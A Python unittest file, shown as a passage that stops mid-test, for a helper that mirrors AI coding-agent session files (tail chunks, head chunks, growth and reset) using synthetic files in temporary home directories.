#!/usr/bin/env python3
"""Tests for swarmbar-helper.py's pure parts.

Run directly: python3 scripts/test-swarmbar-helper.py

Not part of the Xcode test bundle: project.yml lists the scripts it ships
one by one, so nothing here reaches the app. Kept in python because
tail_of is python, and the case it exists to cover (a trailing record
bigger than the read window) is only reproducible against a real file.

python 3.9 compatible, like the helper itself.
"""

import ast
import atexit
import base64
import collections
import contextlib
import errno
import gc
import hashlib
import importlib.util
import io
import json
import linecache
import os
import random
import re
import select
import shutil
import signal
import socket
import stat
import struct
import subprocess
import sys
import tempfile
import threading
import time
import tracemalloc
import unittest
import weakref
import zlib
from unittest import mock

_spec = importlib.util.spec_from_file_location(
    "swarmbar_helper",
    os.path.join(os.path.dirname(os.path.abspath(__file__)), "swarmbar-helper.py"),
)
helper = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(helper)

# main() looks for hook homes as it starts. Every test that does not choose
# its own homes gets an empty one, so none of them ever looks at a real home.
_EMPTY_HOME = tempfile.mkdtemp(prefix="swarmbar-empty-home-")
os.environ.setdefault("SWARMBAR_HELPER_HOMES", _EMPTY_HOME)
atexit.register(shutil.rmtree, _EMPTY_HOME, True)


# Several tests create a home or a config and then ask whether only its owner
# can write it. That judgement reads the mode, and the mode a temp dir gets
# depends on the process umask: macOS defaults to 022, Ubuntu to 002, which
# makes every temp home group-writable and the helper correctly refuses it.
# Pin 022 for the whole run, so a test that means a specific mode chmods it
# and every other test sees the same modes on every OS.
_PREVIOUS_UMASK = os.umask(0o022)
atexit.register(os.umask, _PREVIOUS_UMASK)


def record(text):
    """One JSONL record of roughly `text` shape, newline terminated."""
    return text + "\n"


def big_record(marker, size):
    """A single record of at least `size` bytes, uniquely identifiable."""
    padding = "x" * max(size - len(marker) - 16, 0)
    return '{"m":"%s","pad":"%s"}\n' % (marker, padding)


def too_deep_under(*heads):
    """A stand-in for os.path.realpath that raises RecursionError for any
    of `heads` or a path beneath one, as realpath before Python 3.13 does
    on a long link chain, and resolves everything else as usual."""
    real = os.path.realpath

    def resolve(path, *args, **kwargs):
        if any(path == head or path.startswith(head + os.sep) for head in heads):
            raise RecursionError("maximum recursion depth exceeded")
        return real(path, *args, **kwargs)
    return resolve


class CountedReads(object):
    """Stands in for open(), adding up the bytes read of each path, whatever
    became of them."""

    def __init__(self):
        self.read = {}
        self.real = open

    def __call__(self, path, *args, **kwargs):
        handle, counts = self.real(path, *args, **kwargs), self.read

        class Counted(object):
            def __enter__(self):
                handle.__enter__()
                return self

            def __exit__(self, *info):
                return handle.__exit__(*info)

            def __getattr__(self, name):
                return getattr(handle, name)

            def read(self, *args):
                data = handle.read(*args)
                counts[path] = counts.get(path, 0) + len(data)
                return data
        return Counted()

    def total(self, under=""):
        return sum(count for path, count in self.read.items() if str(path).startswith(under))


class Touched(object):
    """Every path the os calls a snapshot makes really reach, links the
    kernel follows on the way included, so a test can say that nothing
    behind a link was touched. `calls` counts each kind."""

    KINDS = ("stat", "lstat", "readlink", "open", "scandir", "listdir")

    def __init__(self):
        self.paths, self.calls = [], dict((kind, 0) for kind in self.KINDS)
        self.fds = {}
        self.real = dict((kind, getattr(os, kind)) for kind in self.KINDS)
        self.busy = False

    def __enter__(self):
        self.patches = [mock.patch.object(helper.os, kind, self.watching(kind))
                        for kind in self.KINDS]
        for patch in self.patches:
            patch.start()
        return self

    def __exit__(self, *info):
        for patch in self.patches:
            patch.stop()

    def follows(self, kind, args, kwargs):
        if kind == "stat":
            return kwargs.get("follow_symlinks", True)
        return kind in ("scandir", "listdir") or (kind == "open" and not args[1] & os.O_NOFOLLOW)

    def watching(self, kind):
        def call(*args, **kwargs):
            if self.busy:
                return self.real[kind](*args, **kwargs)
            self.busy = True
            try:
                self.calls[kind] += 1
                path = args[0] if args else "."
                if isinstance(path, int):
                    full = self.fds.get(path)
                else:
                    base = self.fds.get(kwargs.get("dir_fd"))
                    full = os.path.join(base, path) if base else os.path.abspath(path)
                    parent, name = os.path.split(full)
                    full = os.path.realpath(full) if self.follows(kind, args, kwargs) \
                        else os.path.join(os.path.realpath(parent), name)
                if full is not None:
                    self.paths.append(full)
                result = self.real[kind](*args, **kwargs)
                if kind == "open":
                    self.fds[result] = full
                return result
            finally:
                self.busy = False
        return call

    def under(self, directory):
        return [path for path in self.paths
                if path == directory or path.startswith(directory + "/")]


def look_at(test, home):
    """What the probe looks at `home` with, closed when `test` ends."""
    look = helper.HomeLook(home)
    test.addCleanup(look.close)
    return look


def stop_the_clock(test):
    """No time passes for the helper while `test` runs. Each home's look has
    a share of the time, and a test about something else must not depend on
    how busy the machine is."""
    clock = mock.patch.object(helper.time, "monotonic", lambda: 1000.0)
    clock.start()
    test.addCleanup(clock.stop)


def forget_snapshots():
    """Everything one snapshot leaves for the next, as a new helper has it."""
    for memory in (helper.SHIPPED, helper.KEPT, helper.BARREN, helper.PLACE_IN_TURN):
        memory.clear()


class TailOfTests(unittest.TestCase):
    def setUp(self):
        self.dir = tempfile.mkdtemp(prefix="swarmbar-helper-test-")

    def tearDown(self):
        shutil.rmtree(self.dir, ignore_errors=True)

    def write(self, name, text):
        path = os.path.join(self.dir, name)
        with open(path, "wb") as handle:
            handle.write(text.encode("utf-8"))
        return path, os.stat(path).st_size

    def tail(self, name, text):
        path, size = self.write(name, text)
        return helper.tail_of(path, size)

    def test_small_file_returns_whole(self):
        text = record('{"a":1}') + record('{"b":2}')
        self.assertEqual(self.tail("small.jsonl", text), text)

    def test_trailing_partial_line_is_trimmed(self):
        text = record('{"a":1}') + '{"b":2'
        self.assertEqual(self.tail("partial.jsonl", text), record('{"a":1}'))

    def test_file_with_no_complete_record_is_incomplete(self):
        self.assertIs(self.tail("fresh.jsonl", '{"a":1'), helper.INCOMPLETE)

    def test_empty_file_is_incomplete(self):
        self.assertIs(self.tail("empty.jsonl", ""), helper.INCOMPLETE)

    def test_trailing_record_larger_than_the_window_is_returned_whole(self):
        # The regression this whole guard exists for. The last record is
        # bigger than TAIL_BYTES, so a fixed 64 KB window finds no newline
        # and used to return "", which deletes the row on the Mac.
        text = record('{"first":1}') + big_record("huge", helper.TAIL_BYTES + 4096)
        result = self.tail("oversized.jsonl", text)
        self.assertNotEqual(result, "")
        self.assertIsInstance(result, str)
        self.assertIn('"m":"huge"', result)
        self.assertTrue(result.endswith("\n"))
        # A whole record, not a fragment of one. Doubling to 128 KB covers
        # this whole file, so the earlier record comes back too, which is
        # the same "reading from offset 0 always counts as complete" rule
        # the local monitor follows.
        lines = result.strip().splitlines()
        self.assertEqual(json.loads(lines[-1])["m"], "huge")
        self.assertEqual(json.loads(lines[0])["first"], 1)

    def test_oversized_trailing_record_still_yields_complete_json(self):
        text = record('{"first":1}') + big_record("huge", helper.TAIL_BYTES * 3)
        result = self.tail("oversized3.jsonl", text)
        self.assertIsInstance(result, str)
        parsed = [json.loads(line) for line in result.strip().splitlines()]
        self.assertEqual(parsed[-1]["m"], "huge")

    def test_complete_records_after_an_oversized_one_are_returned(self):
        text = (record('{"first":1}')
                + big_record("huge", helper.TAIL_BYTES + 4096)
                + record('{"last":1}'))
        result = self.tail("after.jsonl", text)
        self.assertIsInstance(result, str)
        self.assertIn('"last":1', result)

    def test_record_beyond_the_ceiling_is_omitted_not_emptied(self):
        # MAX_TAIL_BYTES is 4 MB, too slow to build honestly in a test, so
        # the ceiling is lowered for this one case. The branch under test is
        # the same one.
        original = helper.MAX_TAIL_BYTES
        helper.MAX_TAIL_BYTES = helper.TAIL_BYTES * 2
        try:
            text = record('{"first":1}') + big_record(
                "huge", helper.TAIL_BYTES * 4)
            result = self.tail("ceiling.jsonl", text)
            self.assertIs(result, helper.OVERSIZED)
            self.assertNotEqual(result, "")
        finally:
            helper.MAX_TAIL_BYTES = original

    def test_widening_the_window_reads_only_what_is_in_front(self):
        # Each doubling read the whole window again, so a file with no
        # complete record in its last 4 MB cost 8 MB on every snapshot.
        for text, read in ((record('{"first":1}') * 90000 + big_record("wide", 300000), 512 * 1024),
                           ("x" * (helper.MAX_TAIL_BYTES + 5), helper.MAX_TAIL_BYTES),
                           (record('{"a":1}'), 8)):
            path, size = self.write("wide.jsonl", text)
            reads = CountedReads()
            with mock.patch("builtins.open", reads):
                found = helper.tail_window(path, size)
            self.assertEqual(reads.total(), read)
            if isinstance(found, tuple):
                offset, data, first = found
                self.assertEqual(data, text.encode("utf-8")[offset:])
                self.assertEqual(text[offset + first - 1] if offset + first else "\n", "\n")

    def test_a_file_cut_short_while_it_is_read_is_unreadable(self):
        # The part in front no longer reaches the bytes already held, and
        # joined they would be bytes the file never had in a row.
        path, size = self.write("cut.jsonl", record('{"a":1}') + "x" * (helper.TAIL_BYTES * 3))
        real, seeks = open, []

        def cutting(*args, **kwargs):
            handle = real(*args, **kwargs)

            class Cutting(object):
                def __enter__(self):
                    return self

                def __exit__(self, *info):
                    handle.close()

                def seek(self, offset):
                    seeks.append(offset)
                    if len(seeks) == 2:
                        os.truncate(path, 100)
                    return handle.seek(offset)

                def read(self, count):
                    return handle.read(count)
            return Cutting()
        with mock.patch("builtins.open", cutting):
            self.assertIsNone(helper.tail_window(path, size))
        self.assertEqual(len(seeks), 2)

    def test_unreadable_file_returns_none(self):
        self.assertIsNone(helper.tail_of(os.path.join(self.dir, "nope.jsonl"), 10))

    def test_window_stops_at_the_first_complete_record_boundary(self):
        # A normal large file: many small records, well past TAIL_BYTES.
        # The first window already holds complete records, so the tail is
        # bounded rather than the whole file.
        text = "".join(record('{"i":%d}' % i) for i in range(20000))
        result = self.tail("many.jsonl", text)
        self.assertIsInstance(result, str)
        self.assertLess(len(result), helper.TAIL_BYTES)
        self.assertTrue(result.endswith(record('{"i":19999}')))


def decode_chunks(entry):
    """[(offset, bytes)] for one manifest entry."""
    return [(offset, base64.b64decode(data)) for offset, data in entry["chunks"]]


class ManifestTests(unittest.TestCase):
    """The protocol 3 snapshot, against a temporary home.

    Every file here is synthetic and lives under a temp dir that
    SWARMBAR_HELPER_HOMES points at, so no real agent state is read.
    """

    def setUp(self):
        stop_the_clock(self)
        self.home = os.path.realpath(tempfile.mkdtemp(prefix="swarmbar-manifest-"))
        self.env = mock.patch.dict(os.environ, {"SWARMBAR_HELPER_HOMES": self.home})
        self.env.start()
        # ps and lsof are not what these tests are about, and on a machine
        # with live agents they make every snapshot slow.
        self.ps = mock.patch.object(helper, "agent_processes", return_value=[])
        self.ps.start()
        helper.SHIPPED.clear()

    def tearDown(self):
        self.ps.stop()
        self.env.stop()
        helper.SHIPPED.clear()
        shutil.rmtree(self.home, ignore_errors=True)

    def put(self, relative, data, mode="wb"):
        path = os.path.join(self.home, relative)
        os.makedirs(os.path.dirname(path), exist_ok=True)
        if isinstance(data, str):
            data = data.encode("utf-8")
        with open(path, mode) as handle:
            handle.write(data)
        return path

    def read(self, path):
        with open(path, "rb") as handle:
            return handle.read()

    def entry(self, snap, path):
        for item in snap["files"]:
            if item["path"] == path:
                return item
        return None

    def many_records(self, count, partial=""):
        return "".join(record('{"i":%d,"pad":"%s"}' % (i, "y" * 40))
                       for i in range(count)) + partial

    EVENTS = ".grok/sessions/s1/abc/events.jsonl"

    def test_first_snapshot_ships_tail_chunk_at_true_offset(self):
        # Well past TAIL_BYTES, and mid-write: the last line is partial.
        path = self.put(self.EVENTS, self.many_records(4000, partial='{"i":"half'))
        content = self.read(path)
        snap = helper.snapshot()
        self.assertEqual(snap["protocol"], 3)
        self.assertEqual(snap["stream"], helper.STREAM_ID)
        item = self.entry(snap, path)
        self.assertIsNotNone(item)
        self.assertTrue(item["reset"])
        self.assertEqual(item["size"], len(content))
        chunks = decode_chunks(item)
        self.assertEqual(len(chunks), 1)
        offset, data = chunks[0]
        self.assertGreater(offset, 0)
        # The bytes are the file's own bytes at that offset, through the
        # size the manifest reports, so the next growth chunk lines up.
        self.assertEqual(data, content[offset:])
        self.assertEqual(offset + len(data), item["size"])
        self.assertLessEqual(len(data), helper.TAIL_BYTES)

    def test_a_grok_sessions_events_are_read_before_its_calls(self):
        # Two sessions, since each file's pattern takes in every session.
        paths = [[self.put(".grok/sessions/s1/%s/%s.jsonl" % (session, name), self.many_records(3))
                  for name in ("events", "updates")] for session in ("abc", "abd")]
        read, chunks = [], helper.file_chunks

        def noted(spec, path, *rest, **named):
            read.append(path)
            return chunks(spec, path, *rest, **named)
        with mock.patch.object(helper, "file_chunks", side_effect=noted):
            helper.snapshot()
        for events, updates in paths:
            self.assertLess(read.index(events), read.index(updates))

    def test_second_snapshot_ships_nothing_for_unchanged_file(self):
        path = self.put(self.EVENTS, self.many_records(10))
        helper.snapshot()
        item = self.entry(helper.snapshot(), path)
        # Still listed: the manifest names every in-scope file every time.
        self.assertIsNotNone(item)
        self.assertEqual(item["chunks"], [])
        self.assertFalse(item["reset"])

    def test_append_ships_only_growth(self):
        path = self.put(self.EVENTS, self.many_records(10))
        old_size = os.stat(path).st_size
        helper.snapshot()
        appended = record('{"added":true}') + '{"half'
        self.put(self.EVENTS, appended, mode="ab")
        item = self.entry(helper.snapshot(), path)
        self.assertFalse(item["reset"])
        self.assertEqual(decode_chunks(item), [(old_size, appended.encode("utf-8"))])

    def test_shrink_resets(self):
        path = self.put(self.EVENTS, self.many_records(50))
        helper.snapshot()
        replacement = record('{"fresh":1}')
        self.put(self.EVENTS, replacement)
        item = self.entry(helper.snapshot(), path)
        self.assertTrue(item["reset"])
        self.assertEqual(decode_chunks(item), [(0, replacement.encode("utf-8"))])

    def test_a_file_written_over_to_a_longer_one_ships_whole(self):
        # Longer than it was looks like growth, and the Mac was left with the
        # start of one file and the end of another.
        for before, after in ((50, 80), (2, 3), (1, 300)):
            path = self.put(self.EVENTS, self.many_records(before))
            helper.SHIPPED.clear()
            helper.snapshot()
            replacement = record('{"fresh":1}') + self.many_records(after)
            self.put(self.EVENTS, replacement)
            item = self.entry(helper.snapshot(), path)
            self.assertTrue(item["reset"], before)
            self.assertEqual(decode_chunks(item), [(0, replacement.encode("utf-8"))])
            # What is appended to that is growth again, however little.
            for appended in (record('{"i":1}'), record('{"i":2}')):
                size = os.stat(path).st_size
                self.put(self.EVENTS, appended, mode="ab")
                item = self.entry(helper.snapshot(), path)
                self.assertFalse(item["reset"])
                self.assertEqual(decode_chunks(item), [(size, appended.encode("utf-8"))])

    def test_growth_past_the_ceiling_resets_with_a_fresh_tail(self):
        path = self.put(self.EVENTS, self.many_records(10))
        helper.snapshot()
        original = helper.MAX_TAIL_BYTES
        helper.MAX_TAIL_BYTES = helper.TAIL_BYTES * 2
        try:
            self.put(self.EVENTS, self.many_records(4000), mode="ab")
            item = self.entry(helper.snapshot(), path)
        finally:
            helper.MAX_TAIL_BYTES = original
        content = self.read(path)
        self.assertTrue(item["reset"])
        ((offset, data),) = decode_chunks(item)
        self.assertEqual(data, content[offset:])
        self.assertLessEqual(len(data), helper.TAIL_BYTES)

    def test_head_tail_ships_first_line_at_zero(self):
        first = record('{"type":"session_meta","cwd":"/home/u/demo"}')
        path = self.put(".claude/projects/-home-u-demo/a.jsonl",
                        first + self.many_records(4000))
        content = self.read(path)
        item = self.entry(helper.snapshot(), path)
        chunks = decode_chunks(item)
        self.assertEqual(len(chunks), 2)
        self.assertEqual(chunks[0], (0, first.encode("utf-8")))
        offset, data = chunks[1]
        self.assertEqual(data, content[offset:])

    def test_codex_head_grows_past_a_large_first_line(self):
        first = record('{"type":"session_meta","base":"%s"}' % ("z" * 40000))
        path = self.put(".codex/sessions/2026/10/22/rollout-demo.jsonl",
                        first + self.many_records(10))
        item = self.entry(helper.snapshot(), path)
        self.assertEqual(decode_chunks(item)[0], (0, first.encode("utf-8")))

    LAST_PROMPT = record('{"type":"last-prompt","lastPrompt":"Synthetic prompt."}')
    STAMPED = record('{"type":"user","timestamp":"2026-10-01T10:00:00.000Z","cwd":"/home/u/demo"}')

    def test_claude_head_runs_to_the_first_timestamped_line(self):
        path = self.put(".claude/projects/-home-u-demo/b.jsonl",
                        self.LAST_PROMPT + self.STAMPED + self.many_records(4000))
        chunks = decode_chunks(self.entry(helper.snapshot(), path))
        self.assertEqual(chunks[0], (0, (self.LAST_PROMPT + self.STAMPED).encode("utf-8")))

    def test_claude_head_without_a_timestamp_in_the_cap_is_the_first_line(self):
        content = self.LAST_PROMPT + self.many_records(200) + self.STAMPED
        path = self.put(".claude/projects/-home-u-demo/c.jsonl", content)
        size = os.stat(path).st_size
        self.assertEqual(helper.stamped_head_chunk(path, size, limit=4096),
                         (0, self.LAST_PROMPT.encode("utf-8")))
        # Within a cap that reaches it, the same file runs to the stamp.
        self.assertEqual(helper.stamped_head_chunk(path, size)[1], content.encode("utf-8"))

    def test_a_head_of_minimal_lines_costs_a_few_looks_not_a_million(self):
        # Every line of a head was decoded until one carried a timestamp,
        # and a home's owner chooses how the bytes split into lines: a
        # megabyte of empty ones took seconds of a snapshot, for each file.
        size = helper.MAX_HEAD_BYTES
        for line, decodes in ((b"\n", 0), (b"[]\n", 0), (b" {}\n", 0),
                              (b"{}\n", helper.HEAD_LINES_MAX)):
            path = self.put(".claude/projects/-p/minimal.jsonl", line * (size // len(line)))
            decoded, reads = [], CountedReads()
            real = helper.loads_untrusted
            with mock.patch.object(helper, "loads_untrusted",
                                   lambda text: decoded.append(text) or real(text)), \
                    mock.patch("builtins.open", reads):
                found = helper.stamped_head_chunk(path, os.stat(path).st_size)
            self.assertEqual(found, (0, line), line)
            self.assertLessEqual(len(decoded), decodes, line)
            # Nor is the rest of a head read once the looking is over.
            self.assertLessEqual(reads.total(), helper.HEAD_BYTES, line)

    def test_a_stamp_past_the_line_cap_leaves_the_first_line(self):
        # The cap is far past any transcript seen: the stamp is on one of
        # the first few records, after a prompt, a mode and a snapshot.
        self.assertGreaterEqual(helper.HEAD_LINES_MAX, 64)
        plain = record('{"type":"mode"}')
        for before, reached in ((helper.HEAD_LINES_MAX - 1, True), (helper.HEAD_LINES_MAX, False)):
            path = self.put(".claude/projects/-p/late.jsonl", plain * before + self.STAMPED)
            head = helper.stamped_head_chunk(path, os.stat(path).st_size)[1].decode("utf-8")
            self.assertEqual(head, plain * before + self.STAMPED if reached else plain)

    def test_a_stamp_behind_a_large_record_is_still_found(self):
        # A pasted prompt makes the first stamped record hundreds of KB.
        big = record('{"type":"user","text":"%s","timestamp":"2026-10-01T10:00:00.000Z"}'
                     % ("x" * 600000))
        path = self.put(".claude/projects/-p/pasted.jsonl", self.LAST_PROMPT + big + self.STAMPED)
        self.assertEqual(helper.stamped_head_chunk(path, os.stat(path).st_size),
                         (0, (self.LAST_PROMPT + big).encode("utf-8")))

    def test_a_head_without_a_newline_ships_as_read(self):
        path = self.put(".claude/projects/-p/endless.jsonl", '{"a":"' + "x" * 100000)
        self.assertEqual(helper.stamped_head_chunk(path, os.stat(path).st_size),
                         (0, self.read(path)))

    def test_codex_head_stays_the_first_line(self):
        first = record('{"type":"session_meta","payload":{"cwd":"/home/u/demo"}}')
        path = self.put(".codex/sessions/2026/10/22/rollout-stamped.jsonl",
                        first + self.STAMPED + self.many_records(10))
        self.assertEqual(decode_chunks(self.entry(helper.snapshot(), path))[0],
                         (0, first.encode("utf-8")))

    def test_overlapping_head_and_tail_agree_on_a_small_file(self):
        content = self.LAST_PROMPT + self.STAMPED + self.many_records(5, partial='{"half')
        path = self.put(".claude/projects/-home-u-demo/d.jsonl", content)
        item = self.entry(helper.snapshot(), path)
        chunks = decode_chunks(item)
        self.assertEqual(len(chunks), 2)
        # The tail starts at zero too, so the head covers part of it. Both
        # are the file's own bytes at their own offsets, so either write
        # order leaves the same mirror.
        self.assertEqual(chunks[1][0], 0)
        for ordered in (chunks, list(reversed(chunks))):
            mirror = bytearray(item["size"])
            for offset, data in ordered:
                mirror[offset:offset + len(data)] = data
            self.assertEqual(bytes(mirror), content.encode("utf-8"))

    def make_deep_tree(self, relative, depth):
        """`depth` nested one-letter directories under `relative`, made one
        level at a time so no single call needs the whole path."""
        path = os.path.join(self.home, relative)
        os.makedirs(path, exist_ok=True)
        for _ in range(depth):
            path = os.path.join(path, "a")
            os.mkdir(path)
        return path

    def test_deep_codex_tree_does_not_fail_the_snapshot(self):
        # One user's tree must not blind the whole host. The recursion limit
        # is lowered so the tree that would overflow it stays well inside
        # macOS's PATH_MAX; on Linux the same failure needs ~1,000 levels.
        good = self.put(".codex/sessions/2026/10/22/rollout-good.jsonl",
                        record('{"type":"session_meta"}') + self.many_records(5))
        deep = self.make_deep_tree(".codex/sessions/deep", 200)
        self.put(os.path.relpath(os.path.join(deep, "rollout-deep.jsonl"), self.home),
                 record('{"type":"session_meta"}'))
        limit = sys.getrecursionlimit()
        sys.setrecursionlimit(len(__import__("inspect").stack()) + 120)
        try:
            snap = helper.snapshot()
        finally:
            sys.setrecursionlimit(limit)
        self.assertTrue(snap["ok"])
        self.assertIsNotNone(self.entry(snap, good))
        # Past the walk's depth bound the tree is reported, never read as
        # empty, so the Mac keeps whatever it mirrors beneath it.
        reasons = [item["reason"] for item in snap["omitted"]
                   if item["path"].startswith(os.path.join(self.home, ".codex/sessions/deep/"))]
        self.assertEqual(len(reasons), 1)
        self.assertIn("deeper than", reasons[0])

    def test_deeply_nested_first_line_ships_as_a_plain_head(self):
        nested = "[" * 10000 + "\n"
        content = nested + self.STAMPED.replace("timestamp", "ts") + self.many_records(5)
        path = self.put(".claude/projects/-home-u-demo/nested.jsonl", content)
        snap = helper.snapshot()
        self.assertTrue(snap["ok"])
        # No line carries a timestamp, so the head is the first line alone.
        self.assertEqual(decode_chunks(self.entry(snap, path))[0], (0, nested.encode("utf-8")))
        # The same inside an object, which is one the decoder is given.
        nested = '{"a":' + "[" * 100000 + "\n"
        self.assertFalse(helper.has_timestamp(nested.encode("utf-8")))
        path = self.put(".claude/projects/-home-u-demo/nested2.jsonl", nested + content)
        snap = helper.snapshot()
        self.assertTrue(snap["ok"])
        self.assertEqual(decode_chunks(self.entry(snap, path))[0], (0, nested.encode("utf-8")))

    def test_one_file_that_fails_is_omitted_and_the_rest_ship(self):
        good = self.put(self.EVENTS, self.many_records(5))
        bad = self.put(".grok/sessions/s1/abd/events.jsonl", self.many_records(5))
        real = helper.file_chunks

        def failing(spec, path, *rest):
            if path == bad:
                raise RuntimeError("synthetic")
            return real(spec, path, *rest)

        with mock.patch.object(helper, "file_chunks", side_effect=failing):
            snap = helper.snapshot()
        self.assertTrue(snap["ok"])
        self.assertIsNotNone(self.entry(snap, good))
        self.assertIsNone(self.entry(snap, bad))
        self.assertIn(bad, [item["path"] for item in snap["omitted"]])

    def test_a_pattern_that_fails_to_expand_omits_its_base(self):
        good = self.put(self.EVENTS, self.many_records(5))
        with mock.patch.object(helper, "subdirectories", side_effect=RuntimeError("synthetic")):
            snap = helper.snapshot()
        self.assertTrue(snap["ok"])
        self.assertIsNotNone(self.entry(snap, good))
        # The codex walk under this home failed, which is "could not look",
        # so the home is omitted rather than its sessions read as gone.
        self.assertIn(self.home, [item["path"] for item in snap["omitted"]])

    def test_whole_file_reships_on_change(self):
        path = self.put(".grok/active_sessions.json", '{"sessions":[]}')
        first = self.entry(helper.snapshot(), path)
        self.assertTrue(first["reset"])
        self.assertEqual(decode_chunks(first), [(0, b'{"sessions":[]}')])
        self.assertEqual(self.entry(helper.snapshot(), path)["chunks"], [])
        self.put(".grok/active_sessions.json", '{"sessions":[1]}')
        later = os.stat(path).st_mtime + 5
        os.utime(path, (later, later))
        changed = self.entry(helper.snapshot(), path)
        self.assertTrue(changed["reset"])
        self.assertEqual(decode_chunks(changed), [(0, b'{"sessions":[1]}')])

    def test_old_file_outside_window_is_not_listed(self):
        path = self.put(self.EVENTS, self.many_records(5))
        old = time.time() - helper.DISCOVERY_WINDOW_SECONDS - 60
        os.utime(path, (old, old))
        snap = helper.snapshot()
        self.assertIsNone(self.entry(snap, path))
        # An unwindowed spec keeps an equally old file.
        history = self.put(".gemini/antigravity-cli/history.jsonl", record('{"p":1}'))
        os.utime(history, (old, old))
        self.assertIsNotNone(self.entry(helper.snapshot(), history))

    def test_file_that_leaves_and_returns_ships_fresh(self):
        path = self.put(self.EVENTS, self.many_records(5))
        helper.snapshot()
        os.remove(path)
        self.assertIsNone(self.entry(helper.snapshot(), path))
        self.assertNotIn(path, helper.SHIPPED)
        self.put(self.EVENTS, self.many_records(5))
        item = self.entry(helper.snapshot(), path)
        self.assertTrue(item["reset"])
        self.assertEqual(decode_chunks(item)[0][0], 0)

    def test_backup_named_claude_root_is_skipped_with_warning(self):
        live = self.put(".claude/projects/-p/a.jsonl", record('{"type":"user"}'))
        backup = self.put(".claude.pre-move-backup/projects/-p/b.jsonl",
                          record('{"type":"user"}'))
        # A second name for the live root must not list its files twice.
        os.symlink(os.path.join(self.home, ".claude"),
                   os.path.join(self.home, ".claude-alias"))
        snap = helper.snapshot()
        paths = [f["path"] for f in snap["files"]]
        self.assertIn(live, paths)
        self.assertNotIn(backup, paths)
        self.assertEqual(sum(p.endswith("/a.jsonl") for p in paths), 1)
        self.assertTrue(any(".claude.pre-move-backup" in w for w in snap["warnings"]),
                        snap["warnings"])

    def test_conversation_db_only_with_presence_lock(self):
        base = ".gemini/antigravity-cli/"
        lock = self.put(base + "presence/conv-a.lock", "")
        live = self.put(base + "conversations/conv-a.db", b"SQLite synthetic a")
        wal = self.put(base + "conversations/conv-a.db-wal", b"wal a")
        ended = self.put(base + "conversations/conv-b.db", b"SQLite synthetic b")
        snap = helper.snapshot()
        self.assertIsNotNone(self.entry(snap, live))
        self.assertIsNotNone(self.entry(snap, wal))
        self.assertIsNone(self.entry(snap, ended))
        # A presence lock is listed for its existence and times, never read.
        lock_item = self.entry(snap, lock)
        self.assertIsNotNone(lock_item)
        self.assertEqual(lock_item["chunks"], [])

    def test_oversized_whole_file_is_omitted_not_empty(self):
        original = helper.WHOLE_MAX_BYTES
        helper.WHOLE_MAX_BYTES = 16
        try:
            path = self.put(".local/share/opencode/opencode.db", b"x" * 64)
            snap = helper.snapshot()
        finally:
            helper.WHOLE_MAX_BYTES = original
        self.assertIsNone(self.entry(snap, path))
        self.assertIn({"path": path, "reason": "too large"}, snap["omitted"])

    def test_tail_with_no_complete_record_is_omitted_not_empty(self):
        path = self.put(self.EVENTS, '{"i":"still being written')
        snap = helper.snapshot()
        self.assertIsNone(self.entry(snap, path))
        self.assertEqual([o["path"] for o in snap["omitted"]], [path])
        self.assertNotIn(path, helper.SHIPPED)

    def test_tail_over_the_ceiling_is_omitted_not_empty(self):
        original = helper.MAX_TAIL_BYTES
        helper.MAX_TAIL_BYTES = helper.TAIL_BYTES * 2
        try:
            path = self.put(self.EVENTS, record('{"first":1}')
                            + big_record("huge", helper.TAIL_BYTES * 4))
            snap = helper.snapshot()
        finally:
            helper.MAX_TAIL_BYTES = original
        self.assertIsNone(self.entry(snap, path))
        (omitted,) = snap["omitted"]
        self.assertEqual(omitted["path"], path)
        self.assertIn("no complete record", omitted["reason"])

    def test_ancestor_dirs_are_listed(self):
        session = ".kimi-code/sessions/wd_demo_0a1b/session_1234"
        self.put(session + "/state.json", '{"status":"idle"}')
        self.put(session + "/agents/main/wire.jsonl", record('{"t":1}'))
        os.makedirs(os.path.join(self.home, ".grok/sessions/s1/abc/subagents/sub-1"))
        snap = helper.snapshot()
        dirs = [d["path"] for d in snap["dirs"]]
        for relative in (".kimi-code", ".kimi-code/sessions",
                         ".kimi-code/sessions/wd_demo_0a1b", session,
                         session + "/agents", session + "/agents/main",
                         ".grok/sessions/s1/abc/subagents/sub-1"):
            self.assertIn(os.path.join(self.home, relative), dirs)
        self.assertNotIn(self.home, dirs)
        self.assertEqual(len(dirs), len(set(dirs)))
        for item in snap["dirs"]:
            self.assertIn("mtime", item)
            self.assertIn("created", item)

    def test_sqlite_shm_sidecars_are_not_shipped(self):
        opencode = ".local/share/opencode/"
        agy = ".gemini/antigravity-cli/"
        self.put(agy + "presence/conv-a.lock", "")
        kept = [self.put(opencode + "opencode.db", b"db"),
                self.put(opencode + "opencode.db-wal", b"wal"),
                self.put(agy + "conversation_summaries.db", b"db"),
                self.put(agy + "conversation_summaries.db-wal", b"wal"),
                self.put(agy + "conversations/conv-a.db", b"db"),
                self.put(agy + "conversations/conv-a.db-wal", b"wal")]
        dropped = [self.put(opencode + "opencode.db-shm", b"shm"),
                   self.put(agy + "conversation_summaries.db-shm", b"shm"),
                   self.put(agy + "conversations/conv-a.db-shm", b"shm")]
        snap = helper.snapshot()
        for path in kept:
            self.assertIsNotNone(self.entry(snap, path), path)
        for path in dropped:
            self.assertIsNone(self.entry(snap, path), path)

    def test_codex_first_ship_covers_the_widest_fallback_window(self):
        spec = [s for s in helper.SPECS if s.tool == "codex"][0]
        self.assertEqual(spec.tail_start, helper.MAX_TAIL_BYTES)

    def test_failed_snapshot_does_not_advance_shipped(self):
        path = self.put(self.EVENTS, self.many_records(10))
        old_size = os.stat(path).st_size
        helper.snapshot()
        appended = record('{"added":true}')
        self.put(self.EVENTS, appended, mode="ab")
        for part, name in ((helper, "agent_processes"), (helper.platform, "node")):
            with mock.patch.object(part, name, side_effect=RuntimeError("synthetic")):
                with self.assertRaises(RuntimeError):
                    helper.snapshot()
        # The growth the failed snapshot built is shipped again, not lost.
        item = self.entry(helper.snapshot(), path)
        self.assertEqual(decode_chunks(item), [(old_size, appended.encode("utf-8"))])

    @unittest.skipIf(os.geteuid() == 0, "root reads a chmod 000 directory anyway")
    def test_unreadable_directory_is_omitted_not_silent(self):
        session = os.path.join(self.home, ".kimi-code/sessions/wd_demo_0a1b/session_1234")
        self.put(session + "/state.json", '{"status":"idle"}')
        grok = os.path.join(self.home, ".grok/sessions/s1")
        self.put(self.EVENTS, record('{"t":1}'))
        os.chmod(session, 0)
        os.chmod(grok, 0)
        try:
            snap = helper.snapshot()
        finally:
            os.chmod(session, 0o755)
